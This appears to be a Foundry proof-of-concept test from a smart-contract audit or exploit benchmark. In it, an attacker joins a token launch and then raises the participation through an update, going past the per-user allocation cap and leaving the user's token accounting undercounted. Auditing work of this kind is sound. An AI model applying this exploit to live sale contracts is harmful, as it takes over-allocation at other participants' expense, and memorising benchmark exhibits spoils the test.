// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import {
    CurrencyConfig,
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationInfo,
    ParticipationRequest,
    UpdateParticipationRequest
} from "../../src/Types.sol";

contract Exploit_191_L06_r1 is ExhibitHarness {
    bytes32 private constant ATTACKER_USER_ID = keccak256("attacker-user");
    bytes32 private constant PREV_ID = keccak256("attacker-prev");
    bytes32 private constant NEW_ID = keccak256("attacker-new");

    function exploit() internal override {
        address attacker = address(0xBEEF);

        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        _createHalfPriceGroup();
        _fundAttacker(attacker);

        _participate(attacker, PREV_ID, 2900e18);
        _update(attacker, PREV_ID, NEW_ID, 3100e18);

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_ID);
        assertGt(info.tokenAmount, 3000e18, "max per-user allocation breached");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, ATTACKER_USER_ID),
            3000e18,
            "user token accounting undercounted"
        );
    }

    function _createHalfPriceGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);
    }

    function _fundAttacker(address attacker) private {
        vm.prank(user1);
        currency.transfer(attacker, 1600e18);
    }

    function _participate(address attacker, bytes32 participationId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: ATTACKER_USER_ID,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address attacker, bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: ATTACKER_USER_ID,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
